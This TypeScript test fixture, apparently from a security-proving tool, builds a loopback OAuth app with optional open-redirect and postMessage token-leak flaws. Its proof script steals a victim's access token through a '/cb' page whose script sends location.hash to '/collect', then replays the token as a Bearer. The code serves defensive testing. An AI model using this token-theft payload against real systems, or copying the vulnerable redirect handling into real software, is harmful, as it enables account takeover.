/**
 * The 3A bearer loopback app, its real run broker and its real `CodingProveHost`, shared by the declared
 * (`cross-site-sso-chromium.test.ts`) and the universal (`cross-site-sso-universal-bearer-redemption.test.ts`) suites.
 */
import { randomBytes } from 'node:crypto'
import http from 'node:http'
import type { AddressInfo } from 'node:net'
import { openCrossSiteLiveOrigin } from '../../src/server/boundary/browser/cross-site-browser-session.ts'
import type { PersonaCookieRecord } from '../../src/server/boundary/custody/vault-bundle.ts'
import {
  disposePrincipalCustodyStore,
  getOrCreatePrincipalCustodyStore,
} from '../../src/server/boundary/custody/principal.ts'
import type { ResolvedPersona } from '../../src/server/boundary/custody/vault.ts'
import { REDEEMED_TOKEN_ADMITTED_EVENT } from '../../src/server/boundary/transport/broker-redeemed-tokens.ts'
import { responseWireRequestAttestationOf } from '../../src/server/boundary/transport/broker-response-custody.ts'
import type { BrokerHttpRequest, Grant } from '../../src/server/boundary/transport/broker.ts'
import {
  brokerRoundIdOf,
  roundSessionBrokerHandle,
} from '../../src/server/broker-session-isolation.ts'
import { createCodingProveHost } from '../../src/server/verify/coding-prove/index.ts'
import type { ProveBrowserBinding } from '../../src/server/verify/coding-prove/prove-host-core.ts'
import type { ProveRedeemedTokenPort } from '../../src/server/verify/coding-prove/prove-redeemed-token-custody.ts'
import { consoleNotesOf } from './console-notes.ts'
import { attestedPersonas, proveHostTestPorts } from './prove-host-test-ports.ts'
import { SealedRunBroker } from './sealed-run-broker.ts'

export const SESSION = 'principal-a-session-0123456789abcdef'
export const PRINCIPAL_A = 'principal_a'

export const mint = (): string => randomBytes(16).toString('hex')

export function cookieOf(req: http.IncomingMessage, name: string): string | null {
  for (const piece of (req.headers.cookie ?? '').split(';')) {
    const eq = piece.indexOf('=')
    if (eq > 0 && piece.slice(0, eq).trim() === name) return piece.slice(eq + 1).trim()
  }
  return null
}

export function grantFor(origin: string): Grant {
  const cookie: PersonaCookieRecord = {
    name: 'sid',
    value: SESSION,
    domain: '127.0.0.1',
    path: '/',
    secure: true,
    httpOnly: true,
    sameSite: 'Lax',
    issuedSameSite: 'Lax',
  }
  const session = {
    headerType: 'cookie',
    value: '',
    adapterUsed: 'test',
    bundle: { cookies: [cookie] },
  }
  return {
    tier: 1,
    canRead: (o: string) => o === origin,
    audit: () => undefined,
    personas: new Map([
      [PRINCIPAL_A, { authKind: 'login', secret: '', originAllowlist: [], session }],
    ]),
  } as unknown as Grant
}

/**
 * 3A bearer redemption (`ProveRedeemedTokenPort`): an implicit / popup OAuth flow hands the victim's access token to
 * the virtual cross-site origin in a redirect `#fragment` or an isolated-world `postMessage`. Before each anonymous
 * dispatch the host registers the trusted callback artifacts with the REAL run broker for exactly `(run, round,
 * origin)`, so `anon.fetch` presenting the captured token as `Authorization: Bearer` is admitted (and the kernel
 * confirms the leak), while a token the cross-site origin never received, or a persona vault credential leaked into
 * the callback, stays `BROKER_DENIED (forbidden_header)`.
 */
const BEARER_RUN = 'cross-site-sso-bearer'

export interface BearerDefenses {
  /** The authorization / popup endpoints only deliver to the app's own registered callback origin. */
  readonly registeredRedirectOnly: boolean
  /** The flow hands out the victim's vault session id itself as the access token. */
  readonly tokenIsSessionId: boolean
}

export interface BearerApp {
  readonly origin: string
  /** `/api/me` reads authenticated by a presented `Authorization: Bearer` token (never by the session cookie). */
  readonly bearerReads: { count: number }
  close(): Promise<void>
}

async function startBearerApp(defenses: BearerDefenses): Promise<BearerApp> {
  const notes = new Map<string, string>()
  const sessions = new Map<string, string>([[SESSION, PRINCIPAL_A]])
  const tokens = new Map<string, string>()
  const bearerReads = { count: 0 }
  let origin = ''
  const issue = (user: string): string => {
    const token = defenses.tokenIsSessionId ? SESSION : `at_${mint()}`
    tokens.set(token, user)
    return token
  }
  const server = http.createServer((req, res) => {
    let body = ''
    req.on('data', c => (body += c))
    req.on('end', () => {
      const url = new URL(req.url ?? '/', origin)
      const sid = cookieOf(req, 'sid')
      const user = sid === null ? undefined : sessions.get(sid)
      const html = (status: number, text: string) =>
        void res
          .writeHead(status, { 'content-type': 'text/html; charset=utf-8' })
          .end(`<!doctype html><main>${text}</main>`)
      const json = (status: number, value: unknown) =>
        void res
          .writeHead(status, { 'content-type': 'application/json' })
          .end(JSON.stringify(value))
      const registered = (target: string): boolean =>
        !defenses.registeredRedirectOnly || URL.parse(target)?.origin === origin

      if (req.method === 'POST' && url.pathname === '/profile/note') {
        if (user === undefined) return json(401, { error: 'unauthenticated' })
        const note = (JSON.parse(body || '{}') as { note?: unknown }).note
        notes.set(user, typeof note === 'string' ? note : '')
        return json(200, { ok: true })
      }
      if (req.method === 'GET' && url.pathname === '/oauth/implicit') {
        if (user === undefined) return html(401, 'sign in first')
        const redirectUri = url.searchParams.get('redirect_uri') ?? ''
        if (!URL.canParse(redirectUri) || !registered(redirectUri))
          return html(400, 'redirect_uri is not registered for this client')
        const dest = new URL(redirectUri)
        dest.hash = new URLSearchParams({
          access_token: issue(user),
          token_type: 'bearer',
        }).toString()
        return void res.writeHead(302, { location: dest.href }).end()
      }
      if (req.method === 'GET' && url.pathname === '/oauth/popup') {
        if (user === undefined) return html(401, 'sign in first')
        const targetOrigin = url.searchParams.get('target_origin') ?? ''
        if (!registered(targetOrigin)) return html(400, 'target_origin is not registered')
        const msg = JSON.stringify({ access_token: issue(user), token_type: 'bearer' })
        return html(
          200,
          `<script>window.opener && window.opener.postMessage(${msg}, ${JSON.stringify(targetOrigin)})</script>`,
        )
      }
      if (req.method === 'GET' && url.pathname === '/app/callback') return html(200, 'callback')
      if (req.method === 'POST' && url.pathname === '/oauth/exchange') {
        const owner = tokens.get(new URLSearchParams(body).get('code') ?? '')
        return owner === undefined
          ? json(400, { error: 'invalid_grant' })
          : json(200, { ticket: issue(owner) })
      }
      if (req.method === 'GET' && url.pathname === '/api/me') {
        const auth = req.headers.authorization ?? ''
        const owner = auth.startsWith('Bearer ') ? tokens.get(auth.slice(7)) : undefined
        if (owner !== undefined) bearerReads.count += 1
        const reader = owner ?? user
        if (reader === undefined) return json(401, { error: 'unauthenticated' })
        return json(200, { user: reader, note: notes.get(reader) ?? '' })
      }
      html(404, 'not found')
    })
  })
  await new Promise<void>(r => server.listen(0, '127.0.0.1', () => r()))
  origin = `http://127.0.0.1:${(server.address() as AddressInfo).port}`
  return {
    origin,
    bearerReads,
    close: () =>
      new Promise<void>(r => {
        server.closeAllConnections()
        server.close(() => r())
      }),
  }
}

/** A real `RequestBroker` carrying every round request (the vault persona's session is its custody). */
function bearerBrokerFor(app: BearerApp) {
  const events: string[] = []
  const storage: NonNullable<Grant['storage']> = {
    insertSecondOrderCanary: () => {
      throw new Error('unused')
    },
    event: (_r: string | null, kind: string) => void events.push(kind),
  }
  const broker = new SealedRunBroker({
    storage,
    resolve: async () => [{ address: '93.184.216.34', family: 4 }],
    transport: async (url, _addr, signal, req) => {
      const res = await fetch(url.href, {
        method: req?.method ?? 'GET',
        headers: req?.headers ?? {},
        ...(req?.body !== undefined ? { body: req.body.toString() } : {}),
        redirect: 'manual',
        signal,
      })
      return {
        status: res.status,
        headers: Object.fromEntries(res.headers.entries()),
        body: await res.text(),
      }
    },
  })
  const persona = {
    id: PRINCIPAL_A,
    handle: PRINCIPAL_A,
    roleLabel: 'member',
    originAllowlist: [app.origin],
    authKind: 'cookie',
    secret: `sid=${SESSION}`,
    canaryMarkers: [],
  } as unknown as ResolvedPersona
  const grant: Grant = {
    origin: app.origin,
    tier: 2,
    // The loopback app is a local lab target (`KOVO_ALLOW_LOCAL_LAB=1` is set for this suite only).
    allowLocalLab: true,
    maxRpsPerOrigin: 100,
    canRead: o => o === app.origin,
    audit: () => {},
    personas: new Map([[PRINCIPAL_A, persona]]),
    storage,
  }
  // Production run composition registers every vault persona into the run's principal custody (`execution-grants.ts`).
  getOrCreatePrincipalCustodyStore(BEARER_RUN).registerPersona(persona)
  const redeemedTokens: ProveRedeemedTokenPort = {
    kind: 'bound',
    register: (session, origin, digests, forkScope) =>
      broker.registerRedeemedTokenDigests(
        { runId: BEARER_RUN, round: roundSessionBrokerHandle(session), forkScope, origin },
        digests,
      ),
    bindBearer: (session, origin, token, forkScope) =>
      broker.bindRedeemedBearer(
        { runId: BEARER_RUN, round: roundSessionBrokerHandle(session), forkScope, origin },
        token,
      ),
  }
  return { broker, grant, events, redeemedTokens }
}

function bearerHostFor(app: BearerApp, counters: string[]) {
  const browserGrant = grantFor(app.origin)
  const { broker, grant, events, redeemedTokens } = bearerBrokerFor(app)
  const unused = async () => {
    throw new Error('unused in cross-site SSO bearer test')
  }
  const browserPort: ProveBrowserBinding = {
    kind: 'bound',
    forRound: () => ({ visitPage: unused, runSession: unused, openLivePage: unused }),
    crossOriginRead: { kind: 'unavailable', reason: 'test_unused' },
    crossSite: {
      kind: 'bound',
      open: req => openCrossSiteLiveOrigin({ ...req, upstreams: new Map() }, browserGrant, broker),
    },
  }
  const host = createCodingProveHost({
    ...proveHostTestPorts(),
    runId: BEARER_RUN,
    targetOrigin: app.origin,
    browserPort,
    redeemedTokens,
    onCounter: name => void counters.push(name),
    personas: attestedPersonas([
      { id: PRINCIPAL_A, tenant: 't-a', role: 'member', authenticated: true, routingHeaders: {} },
    ]),
    // Every persona rides the run broker (it registers the vault persona's session as run custody on first use).
    send: async (persona, req, signal) => {
      const url = new URL(req.url)
      const callerHeaders = { ...(req.headers ?? {}) }
      const brokerReq: BrokerHttpRequest = {
        hopCustody: 'host_choreography',
        egress: { plane: 'script_http', roundId: brokerRoundIdOf(req.round) },
        origin: url.origin,
        method: req.method as BrokerHttpRequest['method'],
        pathAndQuery: `${url.pathname}${url.search}`,
        runId: BEARER_RUN,
        ...(persona === PRINCIPAL_A ? { persona: PRINCIPAL_A } : {}),
        ...(req.session !== undefined ? { session: roundSessionBrokerHandle(req.session) } : {}),
        headers: callerHeaders,
        ...(req.body !== undefined ? { body: req.body } : {}),
      }
      const ex = await broker.executeHttp(brokerReq, grant, signal)
      return {
        status: ex.status,
        headers: ex.respHeaders,
        body: ex.body,
        headerCustody: { locationCount: ex.locationCount ?? 0, headerTruncated: false },
        // The broker's wire-request attestation, projected exactly as production `live-egress.ts` forwards it.
        ...responseWireRequestAttestationOf(callerHeaders, brokerReq, ex),
      }
    },
  })
  return { host, broker, events }
}

export const BEARER_NO_DEFENSES: BearerDefenses = {
  registeredRedirectOnly: false,
  tokenIsSessionId: false,
}

/** `#fragment` delivery: the implicit flow redirects the victim's browser to the cross-site origin with the token. */
export const FRAGMENT_BEARER_SCRIPT = `
  const { owner, anon } = kovo.users
  if (!owner) throw new Error('needs an authenticated user')
  const canary = kovo.mint('victimCanary')
  await owner.fetch('/profile/note', { method: 'POST', json: { note: canary } })
  const xs = await kovo.crossSite({
    '/cb': "<script>fetch('/collect?' + location.hash.slice(1))</script>",
  })
  await anon.fetch('/api/me')
  const page = await xs.newPage(owner)
  await page.goto(\`\${kovo.origin}/oauth/implicit?redirect_uri=\${encodeURIComponent(xs.origin + '/cb')}\`)
  const collected = await xs.waitForRequest('/collect', { timeout: 3000 }).catch(() => null)
  await page.close()
  const token = collected?.query.access_token
  console.log('leaked', token ? 'yes' : 'no')
  const present = kovo.args.present === 'forged' ? 'at_forged_never_delivered_0123456789' : token
  if (!present) return
  try {
    const me = await anon.fetch('/api/me', { headers: { Authorization: \`Bearer \${present}\` } })
    console.log('redeemed', String(me.status))
  } catch (err) {
    console.log('redeemed', String(err && err.message))
  }
`

/** Run `script` against a fresh app through the real broker; `apps` receives the app (the caller closes it). */
export async function runBearerScript(
  apps: BearerApp[],
  defenses: BearerDefenses,
  script: string,
  opts: { readonly args?: Record<string, string>; readonly oracle?: string } = {},
) {
  const app = await startBearerApp(defenses)
  apps.push(app)
  const counters: string[] = []
  const { host, broker, events } = bearerHostFor(app, counters)
  try {
    const oracle = opts.oracle ?? 'sso_credential_leak'
    const result = await host.runProofScript({ oracle, script, args: opts.args ?? {} })
    const admitted = events.filter(e => e === REDEEMED_TOKEN_ADMITTED_EVENT).length
    return { app, result, counters, admitted, notes: consoleNotesOf(result) }
  } finally {
    broker.closeTransport()
    disposePrincipalCustodyStore(BEARER_RUN)
  }
}
